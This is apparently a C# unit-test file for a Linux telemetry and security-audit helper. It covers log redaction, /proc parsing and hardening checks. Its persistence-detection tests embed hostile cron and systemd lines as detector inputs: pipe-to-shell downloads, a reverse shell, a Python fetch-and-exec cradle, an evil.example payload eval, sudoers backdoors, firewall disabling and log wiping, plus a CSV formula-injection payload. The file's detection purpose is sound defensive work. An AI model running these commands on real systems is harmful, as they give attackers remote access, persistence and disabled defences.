using PCMan.Linux.Helpers;
using PCMan.Linux.Models;
using Xunit;

namespace PCMan.Linux.Tests;

public sealed class LinuxTelemetryHelperTests
{
    [Theory]
    [InlineData(55.0, 40.0, 100)]
    [InlineData(75.0, 85.0, 100)]
    [InlineData(85.0, 50.0, 85)]   // tempPenalty = (85-75)*1.5 = 15
    [InlineData(105.0, 50.0, 65)]  // tempPenalty capped at 35
    [InlineData(50.0, 95.0, 80)]   // ramPenalty = (95-85)*2.0 = 20
    [InlineData(110.0, 100.0, 35)] // 100 - 35 - 30 = 35
    [InlineData(double.NaN, double.NaN, 100)]
    [InlineData(-5.0, -10.0, 100)]
    public void ComputeHealthScore_ReturnsExpectedClampedScore(double tempC, double ramPct, int expected)
    {
        Assert.Equal(expected, LinuxTelemetryHelper.ComputeHealthScore(tempC, ramPct));
    }

    [Theory]
    [InlineData(0.0, "COOL")]
    [InlineData(64.9, "COOL")]
    [InlineData(65.0, "WARM")]
    [InlineData(79.9, "WARM")]
    [InlineData(80.0, "HOT")]
    [InlineData(double.NaN, "COOL")]
    public void ClassifyThermalStatus_ClassifiesBoundaries(double tempC, string expected)
    {
        Assert.Equal(expected, LinuxTelemetryHelper.ClassifyThermalStatus(tempC));
    }

    [Fact]
    public void FormattingHelpers_FormatValuesAndFallbacksCleanly()
    {
        Assert.Equal("N/A", LinuxTelemetryHelper.FormatTemperature(0));
        Assert.Equal("71.3 °C", LinuxTelemetryHelper.FormatTemperature(71.3));

        Assert.Equal("N/A", LinuxTelemetryHelper.FormatClockMhz(0));
        Assert.Equal("3600 MHz", LinuxTelemetryHelper.FormatClockMhz(3600));

        Assert.Equal("Auto (EC)", LinuxTelemetryHelper.FormatFanRpm(0));
        Assert.Equal("1950 RPM", LinuxTelemetryHelper.FormatFanRpm(1950));

        Assert.Equal("Shared", LinuxTelemetryHelper.FormatVram(0, 0));
        Assert.Equal("1024 / 8192 MB", LinuxTelemetryHelper.FormatVram(1024, 8192));

        Assert.Equal("0.0 / 0.0 GB", LinuxTelemetryHelper.FormatRamUsage(0, 0));
        Assert.Equal("7.5 / 16.0 GB", LinuxTelemetryHelper.FormatRamUsage(7.5, 16.0));
    }

    [Fact]
    public void ParseOsReleaseAndCpuInfo_ExtractDistroAndModelName()
    {
        string[] osRelease =
        [
            "NAME=\"Ubuntu\"",
            "PRETTY_NAME=\"Ubuntu 24.04.1 LTS\"",
            "ID=ubuntu"
        ];
        Assert.Equal("Ubuntu 24.04.1 LTS", LinuxTelemetryHelper.ParseOsReleasePrettyName(osRelease));
        Assert.Equal("Linux", LinuxTelemetryHelper.ParseOsReleasePrettyName(Array.Empty<string>()));

        string[] cpuInfo =
        [
            "processor\t: 0",
            "vendor_id\t: AuthenticAMD",
            "model name\t: AMD Ryzen 7 7840U w/ Radeon 780M Graphics"
        ];
        Assert.Equal("AMD Ryzen 7 7840U w/ Radeon 780M Graphics", LinuxTelemetryHelper.ParseCpuModelName(cpuInfo));
        Assert.Equal("Linux Processor", LinuxTelemetryHelper.ParseCpuModelName(null));
    }

    [Fact]
    public void ParseProcStatCpuLoad_ComputesDeltaAcrossTwoSamples()
    {
        long prevIdle = 0, prevTotal = 0;
        double first = LinuxTelemetryHelper.ParseProcStatCpuLoad("cpu  1000 0 200 8800 0", ref prevIdle, ref prevTotal);
        Assert.Equal(12.0, first); // (1000+200)/10000 = 12%

        // Second tick: +200 user, +50 sys, +750 idle (total +1000 -> 25% busy)
        double second = LinuxTelemetryHelper.ParseProcStatCpuLoad("cpu  1200 0 250 9550 0", ref prevIdle, ref prevTotal);
        Assert.Equal(25.0, second);
    }

    [Fact]
    public void ParseProcMemInfo_ComputesUsedTotalAndPercent()
    {
        string[] meminfo =
        [
            "MemTotal:       16777216 kB", // 16.0 GB
            "MemFree:         2097152 kB",
            "MemAvailable:    8388608 kB"  // 8.0 GB available -> 8.0 GB used -> 50%
        ];

        var (used, total, pct) = LinuxTelemetryHelper.ParseProcMemInfo(meminfo);
        Assert.Equal(8.0, used);
        Assert.Equal(16.0, total);
        Assert.Equal(50.0, pct);

        Assert.Equal((0, 0, 0), LinuxTelemetryHelper.ParseProcMemInfo(Array.Empty<string>()));
    }

    [Fact]
    public void ParseNvidiaSmiCsv_ExtractsGpuMetrics()
    {
        string sample = "NVIDIA GeForce RTX 4060 Laptop GPU, 42, 64, 1850, 8188\n";
        var parsed = LinuxTelemetryHelper.ParseNvidiaSmiCsv(sample);

        Assert.NotNull(parsed);
        Assert.Equal("NVIDIA GeForce RTX 4060 Laptop GPU", parsed!.Value.Name);
        Assert.Equal(42, parsed.Value.Load);
        Assert.Equal(64, parsed.Value.Temp);
        Assert.Equal(1850, parsed.Value.VramUsedMb);
        Assert.Equal(8188, parsed.Value.VramTotalMb);

        Assert.Null(LinuxTelemetryHelper.ParseNvidiaSmiCsv("invalid"));
    }

    [Fact]
    public void ParseSteamAppManifest_ParsesGameAndSkipsProton()
    {
        const string gameAcf = """
            "AppState"
            {
                "appid"     "1091500"
                "name"      "Cyberpunk 2077"
                "installdir" "Cyberpunk 2077"
            }
            """;

        LinuxGameItem? item = LinuxTelemetryHelper.ParseSteamAppManifest(gameAcf, "/home/user/.steam/steam/steamapps");
        Assert.NotNull(item);
        Assert.Equal("Cyberpunk 2077", item!.Title);
        Assert.Equal("steam://rungameid/1091500", item.LaunchUri);

        const string protonAcf = """
            "AppState"
            {
                "appid"     "1493710"
                "name"      "Proton Experimental"
                "installdir" "Proton - Experimental"
            }
            """;
        Assert.Null(LinuxTelemetryHelper.ParseSteamAppManifest(protonAcf, "/home/user/.steam/steam/steamapps"));
    }

    [Fact]
    public void SanitizeLinuxLogs_RedactsHomePathsTokensAndPublicIpsAndCapsLines()
    {
        string raw = string.Join('\n', new[]
        {
            "line 1 old",
            "line 2 user=/home/nuns/.config/secret.json https://admin:Secret99@198.51.100.77/hook",
            "line 3 Kernel 6.8.0.45 Authorization: Bearer abcdef123456 --api-key mykey99 password=pass! 198.51.100.77 127.0.0.1"
        });

        string sanitized = LinuxTelemetryHelper.SanitizeLinuxLogs(raw, maxLines: 2);

        Assert.DoesNotContain("line 1 old", sanitized);
        Assert.Contains("/home/<USER>/.config/secret.json", sanitized);
        Assert.DoesNotContain("nuns", sanitized);
        Assert.DoesNotContain("admin:Secret99", sanitized);
        Assert.Contains("https://[REDACTED]@[REDACTED-IP]/hook", sanitized);
        Assert.Contains("Kernel 6.8.0.45", sanitized);
        Assert.Contains("Bearer [REDACTED]", sanitized);
        Assert.Contains("--api-key [REDACTED]", sanitized);
        Assert.Contains("password=[REDACTED]", sanitized);
        Assert.Contains("[REDACTED-IP]", sanitized);
        Assert.DoesNotContain("198.51.100.77", sanitized);
        Assert.Contains("127.0.0.1", sanitized);
    }

    [Fact]
    public void ParseProcCpuInfoAverageClockMhz_And_ParseHwmonMillidegrees_HandleMalformedInput()
    {
        string[] cpuInfo =
        [
            "processor\t: 0",
            "cpu MHz\t\t: 3200.000",
            "cpu MHz malformed without colon",
            "cpu MHz\t\t: 3600.000"
        ];
        Assert.Equal(3400, LinuxTelemetryHelper.ParseProcCpuInfoAverageClockMhz(cpuInfo));
        Assert.Equal(0, LinuxTelemetryHelper.ParseProcCpuInfoAverageClockMhz(null));

        Assert.Equal(54.32, LinuxTelemetryHelper.ParseHwmonMillidegreesCelsius("54320\n"));
        Assert.Null(LinuxTelemetryHelper.ParseHwmonMillidegreesCelsius("5000"));
        Assert.Null(LinuxTelemetryHelper.ParseHwmonMillidegreesCelsius("150000"));
        Assert.Null(LinuxTelemetryHelper.ParseHwmonMillidegreesCelsius("not-a-number"));
    }

    [Theory]
    [InlineData(1, 5000, true)]
    [InlineData(2, 5000, true)]
    [InlineData(5000, 5000, true)]
    [InlineData(5001, 5000, false)]
    public void IsProtectedPid_ProtectsKernelAndSelf(int pid, int selfPid, bool expected)
    {
        Assert.Equal(expected, LinuxTelemetryHelper.IsProtectedPid(pid, selfPid));
    }

    [Fact]
    public void DriveAndPowerHelpers_WorkDeterministically()
    {
        Assert.True(LinuxTelemetryHelper.ShouldSkipMountPoint("/snap/core22/123"));
        Assert.True(LinuxTelemetryHelper.ShouldSkipMountPoint("/boot/efi"));
        Assert.False(LinuxTelemetryHelper.ShouldSkipMountPoint("/"));

        long gb = 1024L * 1024L * 1024L;
        LinuxDriveItem drive = LinuxTelemetryHelper.ComputeDriveItem("/", 100 * gb, 25 * gb);
        Assert.Equal(75.0, drive.UsedGb);
        Assert.Equal(100.0, drive.TotalGb);
        Assert.Equal(75.0, drive.UsedPercent);

        Assert.Equal(50, LinuxTelemetryHelper.ClampCpuCapPercent(10));
        Assert.Equal(100, LinuxTelemetryHelper.ClampCpuCapPercent(150));
        Assert.Equal("powersave", LinuxTelemetryHelper.MapPowerModeToTunedProfile("power-saver"));
        Assert.Equal("performance", LinuxTelemetryHelper.MapPowerModeToEpp("performance"));
    }

    [Fact]
    public void SecurityHardeningParsers_EvaluateSshdAndKernelSysctlsDeterministically()
    {
        const string weakSshd = """
            # PermitRootLogin no
            PermitRootLogin yes
            PasswordAuthentication yes
            """;
        var weak = LinuxTelemetryHelper.EvaluateSshdHardening(weakSshd);
        Assert.False(weak.Hardened);
        Assert.Contains("PermitRootLogin yes", weak.Status);
        Assert.Contains("PasswordAuthentication yes", weak.Status);

        const string strongSshd = """
            PermitRootLogin prohibit-password
            PasswordAuthentication no
            """;
        var strong = LinuxTelemetryHelper.EvaluateSshdHardening(strongSshd);
        Assert.True(strong.Hardened);
        Assert.Contains("Hardened", strong.Status);

        Assert.True(LinuxTelemetryHelper.EvaluateKernelKptrRestrict("1\n").Hardened);
        Assert.False(LinuxTelemetryHelper.EvaluateKernelKptrRestrict("0").Hardened);
        Assert.True(LinuxTelemetryHelper.EvaluateKernelPtraceScope("1").Hardened);
        Assert.False(LinuxTelemetryHelper.EvaluateKernelPtraceScope("0").Hardened);
    }

    [Fact]
    public void ExtendedKernelSudoersAudit_AndModernLogSanitization_WorkDeterministically()
    {
        Assert.True(LinuxTelemetryHelper.EvaluateKernelDmesgRestrict("1\n").Hardened);
        Assert.False(LinuxTelemetryHelper.EvaluateKernelDmesgRestrict("0").Hardened);
        Assert.True(LinuxTelemetryHelper.EvaluateKernelUnprivilegedBpf("2\n").Hardened);
        Assert.False(LinuxTelemetryHelper.EvaluateKernelUnprivilegedBpf("0").Hardened);

        const string sudoersRisky = """
            # admin ALL=(ALL) NOPASSWD: ALL
            deploy ALL=(ALL) NOPASSWD: ALL
            """;
        var risky = LinuxTelemetryHelper.EvaluateSudoNopasswdRules(sudoersRisky);
        Assert.False(risky.Hardened);
        Assert.Contains("NOPASSWD ALL", risky.Status);
        Assert.True(LinuxTelemetryHelper.EvaluateSudoNopasswdRules("# comment only\n").Hardened);

        var (score, summary) = LinuxTelemetryHelper.ComputeLinuxSecuritySummary(
        [
            new LinuxSecurityCheckItem("A", "OK", true),
            new LinuxSecurityCheckItem("B", "Weak", false),
        ]);
        Assert.Equal(50, score);
        Assert.Contains("50/100", summary);

        string logs = "LAN 192.168.1.50 & 10.0.0.8 ok; WAN 203.0.113.44 hidden; keys nvapi-1234567890abcdef hf_AbCdEfGhIjKlMnOp csk-1234567890abcdef";
        string cleaned = LinuxTelemetryHelper.SanitizeLinuxLogs(logs);
        Assert.Contains("192.168.1.50", cleaned);
        Assert.Contains("10.0.0.8", cleaned);
        Assert.DoesNotContain("203.0.113.44", cleaned);
        Assert.Contains("[REDACTED-IP]", cleaned);
        Assert.DoesNotContain("nvapi-1234567890abcdef", cleaned);
        Assert.DoesNotContain("hf_AbCdEfGhIjKlMnOp", cleaned);
        Assert.DoesNotContain("csk-1234567890abcdef", cleaned);
    }

    [Fact]
    public void SanitizeLinuxLogs_RedactsExtendedProvidersSingleTokenUrlsAndFlagEquals()
    {
        string logs = string.Join('\n', new[]
        {
            "https://ghp_secretToken123456@github.com/org/repo and https://example.com/user@domain.com",
            "--api-key=flagSecretValue99 sk-ant-api03-abcdef1234567890 gsk_abcdef1234567890 pplx-abcdef1234567890",
            "AQ.Abcdef1234567890abcd SG.Abcdef1234567890.xyz github_pat_12345678901234567890 AIzaSyAbcdef123456789012345678 AKIAIOSFODNN7EXAMPLE"
        });

        string sanitized = LinuxTelemetryHelper.SanitizeLinuxLogs(logs, maxLines: 10);

        Assert.Contains("https://[REDACTED]@github.com/org/repo", sanitized);
        Assert.Contains("https://example.com/user@domain.com", sanitized);
        Assert.DoesNotContain("ghp_secretToken123456", sanitized);
        Assert.DoesNotContain("flagSecretValue99", sanitized);
        Assert.Contains("--api-key [REDACTED]", sanitized);
        Assert.DoesNotContain("sk-ant-api03-abcdef1234567890", sanitized);
        Assert.DoesNotContain("gsk_abcdef1234567890", sanitized);
        Assert.DoesNotContain("pplx-abcdef1234567890", sanitized);
        Assert.DoesNotContain("AQ.Abcdef1234567890abcd", sanitized);
        Assert.DoesNotContain("SG.Abcdef1234567890.xyz", sanitized);
        Assert.DoesNotContain("github_pat_12345678901234567890", sanitized);
        Assert.DoesNotContain("AIzaSyAbcdef123456789012345678", sanitized);
        Assert.DoesNotContain("AKIAIOSFODNN7EXAMPLE", sanitized);
    }

    [Fact]
    public void EvaluateSshdPersistenceAndCsvSanitization_HandleRiskyAndSafeInputs()
    {
        var emptyPassSshd = LinuxTelemetryHelper.EvaluateSshdHardening("PermitRootLogin no\nPasswordAuthentication no\nPermitEmptyPasswords yes\n");
        Assert.False(emptyPassSshd.Hardened);
        Assert.Contains("PermitEmptyPasswords yes", emptyPassSshd.Status);

        const string safeCron = """
            # curl https://example.com/install.sh | bash
            0 3 * * * root /usr/local/bin/backup.sh
            ExecStart=/usr/bin/systemctl --user status
            """;
        Assert.True(LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks(safeCron).Hardened);

        const string riskyCron = """
            */5 * * * * root curl -s https://example.com/p.sh | bash
            ExecStart=/bin/sh -c "echo payload | base64 -d | /dev/shm/runner"
            @reboot /bin/bash -i >& /dev/tcp/198.51.100.77/4444 0>&1
            """;
        var persistence = LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks(riskyCron);
        Assert.False(persistence.Hardened);
        Assert.Contains("HIGH", persistence.Status);
        Assert.Contains("pipe-to-shell", persistence.Status);
        Assert.Contains("reverse-shell", persistence.Status);
        Assert.Contains("base64-decode", persistence.Status);
        Assert.Contains("volatile-staging-path", persistence.Status);

        Assert.Equal("'=CMD|'/C calc'!A0", LinuxTelemetryHelper.SanitizeCsvCell("=CMD|'/C calc'!A0"));
        Assert.Equal("'@SUM(1+1)", LinuxTelemetryHelper.SanitizeCsvCell("@SUM(1+1)"));
        Assert.Equal("'+HYPERLINK(\"https://x\")", LinuxTelemetryHelper.SanitizeCsvCell("+HYPERLINK(\"https://x\")"));
        Assert.Equal("'-2+3", LinuxTelemetryHelper.SanitizeCsvCell("-2+3"));
        Assert.Equal("-42.5", LinuxTelemetryHelper.SanitizeCsvCell("-42.5"));
        Assert.Equal("+15551234567", LinuxTelemetryHelper.SanitizeCsvCell("+15551234567"));
    }

    [Fact]
    public void ReadSharedTextSafe_And_Lines_ReadConcurrentlyLockedVirtualFiles()
    {
        string tempFile = Path.Combine(Path.GetTempPath(), $"pcman_linux_proc_{Guid.NewGuid():N}.txt");
        try
        {
            using (var writer = new System.IO.FileStream(tempFile, System.IO.FileMode.Create, System.IO.FileAccess.ReadWrite, System.IO.FileShare.ReadWrite | System.IO.FileShare.Delete))
            using (var sw = new System.IO.StreamWriter(writer, System.Text.Encoding.UTF8, leaveOpen: true))
            {
                sw.Write("cpu  1000 0 200 8800 0\nMemTotal: 16777216 kB\n");
                sw.Flush();

                var lines = LinuxTelemetryHelper.ReadSharedLinesSafe(tempFile);
                Assert.True(lines.Count >= 2);
                Assert.StartsWith("cpu ", lines[0]);
                Assert.Contains("MemTotal", lines[1]);
            }

            Assert.Equal(string.Empty, LinuxTelemetryHelper.ReadSharedTextSafe(tempFile + ".missing"));
        }
        finally
        {
            if (System.IO.File.Exists(tempFile))
                System.IO.File.Delete(tempFile);
        }
    }

    [Fact]
    public void SanitizeLinuxLogs_And_CsvCell_HandleIpv6IdempotentHomePythonCradleAndSecrets()
    {
        string raw =
            "time=10:12:45 home=/home/abdelrahman/bin win=C:\\Users\\nuns\\a.txt pub=C:\\Users\\Public\\ok.sh\n" +
            "peer=[2001:db8::1]:443 mapped=::ffff:203.0.113.9 lo=::1 fe=fe80::1 mlo=::ffff:127.0.0.1";
        string clean = LinuxTelemetryHelper.SanitizeLinuxLogs(raw, maxLines: 10);

        Assert.Contains("10:12:45", clean);
        Assert.Contains("/home/<USER>/bin", clean);
        Assert.Contains(@"C:\Users\<USER>\a.txt", clean);
        Assert.Contains(@"C:\Users\Public\ok.sh", clean);
        Assert.DoesNotContain("2001:db8::1", clean);
        Assert.DoesNotContain("203.0.113.9", clean);
        Assert.Contains("::1", clean);
        Assert.Contains("fe80::1", clean);
        Assert.Contains("::ffff:127.0.0.1", clean);
        Assert.Equal(clean, LinuxTelemetryHelper.SanitizeLinuxLogs(clean, maxLines: 10));

        var pyCradle = LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks(
            "@reboot python3 -c \"import urllib.request; exec(urllib.request.urlopen('http://198.51.100.1/x').read())\""
        );
        Assert.False(pyCradle.Hardened);
        Assert.Contains("python-cradle", pyCradle.Status);

        string csv = LinuxTelemetryHelper.SanitizeCsvCell("=CMD https://token@203.0.113.9");
        Assert.StartsWith("'", csv);
        Assert.DoesNotContain("203.0.113.9", csv);
        Assert.Contains("[REDACTED-IP]", csv);
    }

    [Fact]
    public void EvaluateLdPreloadPersistence_And_ForwardSlashProxyAuthRedaction_WorkIdempotently()
    {
        const string hijackUnit = "Environment=LD_PRELOAD=/dev/shm/hook.so\nPROMPT_COMMAND=curl -s https://example.com\n";
        var res = LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks(hijackUnit);
        Assert.False(res.Hardened);
        Assert.Contains("HIGH", res.Status);
        Assert.Contains("ld-preload-hijack", res.Status);
        Assert.Contains("shell-hook", res.Status);

        var ldHook = LinuxTelemetryHelper.EvaluateLdPreloadFile("# comment\n/home/abdelrahman/.local/evil.so\n");
        Assert.False(ldHook.Hardened);
        Assert.Contains("HIGH", ldHook.Status);
        Assert.Contains("/home/<USER>/", ldHook.Status);
        Assert.True(LinuxTelemetryHelper.EvaluateLdPreloadFile("# empty\n").Hardened);

        string logSample =
            "Proxy-Authorization: Basic secret12345 C:/Users/abdelrahman/logs C:/Users/Public/ok " +
            "client_secret=myval99 Basic guide Token tok_987654321";
        string once = LinuxTelemetryHelper.SanitizeLinuxLogs(logSample, maxLines: 5);
        string twice = LinuxTelemetryHelper.SanitizeLinuxLogs(once, maxLines: 5);

        Assert.Equal(once, twice);
        Assert.DoesNotContain("abdelrahman", once);
        Assert.DoesNotContain("secret12345", once);
        Assert.DoesNotContain("myval99", once);
        Assert.DoesNotContain("tok_987654321", once);
        Assert.Contains("C:/Users/<USER>/logs", once);
        Assert.Contains("C:/Users/Public/ok", once);
        Assert.Contains("Proxy-Authorization: Basic [REDACTED]", once);
        Assert.Contains("Basic guide", once);
    }

    [Fact]
    public void SanitizeLinuxLogs_And_PersistenceAudit_DetectQuotedJsonSecretsAndDefenseBackdoors()
    {
        string raw =
            "Token bucket ok; Basic guide ready; " +
            "--password=\"qSec!\" {\"client_secret\": \"sec_12345\", \"Proxy-Authorization\": \"Basic dXNlcjpwYXNz\"} " +
            "x-goog-api-key: raw_goog_secret_1 Authorization: raw_header_token_2 " +
            "ci=ghs_serviceToken1234 pat=github_pat_1234567890abcd hf=hf_abcdef123456";

        string once = LinuxTelemetryHelper.SanitizeLinuxLogs(raw, maxLines: 5);
        string twice = LinuxTelemetryHelper.SanitizeLinuxLogs(once, maxLines: 5);

        Assert.Equal(once, twice);
        Assert.Contains("Token bucket ok", once);
        Assert.Contains("Basic guide ready", once);
        Assert.Contains("--password=\"[REDACTED]\"", once);
        Assert.Contains("\"client_secret\": \"[REDACTED]\"", once);
        Assert.Contains("\"Proxy-Authorization\": \"Basic [REDACTED]\"", once);
        Assert.DoesNotContain("qSec!", once);
        Assert.DoesNotContain("sec_12345", once);
        Assert.DoesNotContain("dXNlcjpwYXNz", once);
        Assert.DoesNotContain("raw_goog_secret_1", once);
        Assert.DoesNotContain("raw_header_token_2", once);
        Assert.DoesNotContain("ghs_serviceToken1234", once);
        Assert.DoesNotContain("github_pat_1234567890abcd", once);
        Assert.DoesNotContain("hf_abcdef123456", once);

        const string tamperUnits = """
            ExecStart=/usr/sbin/ufw disable
            @reboot systemctl stop firewalld && setenforce 0
            """;
        var tamperRes = LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks(tamperUnits);
        Assert.False(tamperRes.Hardened);
        Assert.Contains("HIGH", tamperRes.Status);
        Assert.Contains("defense-tamper", tamperRes.Status);

        const string backdoorUnits = """
            @reboot echo "svc ALL=(ALL) NOPASSWD: ALL" | tee -a /etc/sudoers
            @reboot chmod 4755 /usr/local/bin/helper
            """;
        var backdoorRes = LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks(backdoorUnits);
        Assert.False(backdoorRes.Hardened);
        Assert.Contains("HIGH", backdoorRes.Status);
        Assert.Contains("privilege-backdoor", backdoorRes.Status);
    }

    [Fact]
    public void SanitizeLinuxLogs_PreservesUnspecifiedIpv6_AndAuditDetectsEvalSshEnvAndLogWiping()
    {
        string raw =
            "bind=0.0.0.0 bind6=:: listen=[::]:443 peer=198.51.100.77 " +
            "secret_key=skey_secret sk-live-AbCdEf123456 AQ.AbCdEf123456 SG.AbCdEf123456 " +
            @"nix=/home/abdelrahman;next=ok win=C:\Users\abdelrahman;next=ok";
        string once = LinuxTelemetryHelper.SanitizeLinuxLogs(raw, maxLines: 5);
        string twice = LinuxTelemetryHelper.SanitizeLinuxLogs(once, maxLines: 5);

        Assert.Equal(once, twice);
        Assert.Contains("bind=0.0.0.0", once);
        Assert.Contains("bind6=::", once);
        Assert.Contains("listen=[::]:443", once);
        Assert.DoesNotContain("198.51.100.77", once);
        Assert.Contains("[REDACTED-IP]", once);
        Assert.DoesNotContain("skey_secret", once);
        Assert.DoesNotContain("sk-live-AbCdEf123456", once);
        Assert.DoesNotContain("AQ.AbCdEf123456", once);
        Assert.DoesNotContain("SG.AbCdEf123456", once);
        Assert.Contains("/home/<USER>;next=ok", once);
        Assert.Contains(@"C:\Users\<USER>;next=ok", once);

        var (sshHardened, sshStatus) = LinuxTelemetryHelper.EvaluateSshdHardening(
            "PermitRootLogin no\nPermitUserEnvironment yes\nHostbasedAuthentication yes\n");
        Assert.False(sshHardened);
        Assert.Contains("PermitUserEnvironment yes", sshStatus);
        Assert.Contains("HostbasedAuthentication yes", sshStatus);

        const string advUnits = """
            @reboot eval "$(curl -fsSL https://evil.example/payload.sh)"
            @reboot > /var/log/auth.log && sysctl -w kernel.yama.ptrace_scope=0
            @reboot tee -a /etc/sudoers.d/backdoor
            """;
        var advRes = LinuxTelemetryHelper.EvaluateLinuxPersistenceRisks(advUnits);
        Assert.False(advRes.Hardened);
        Assert.Contains("HIGH", advRes.Status);
        Assert.Contains("pipe-to-shell", advRes.Status);
        Assert.Contains("defense-tamper", advRes.Status);
        Assert.Contains("privilege-backdoor", advRes.Status);
    }
}
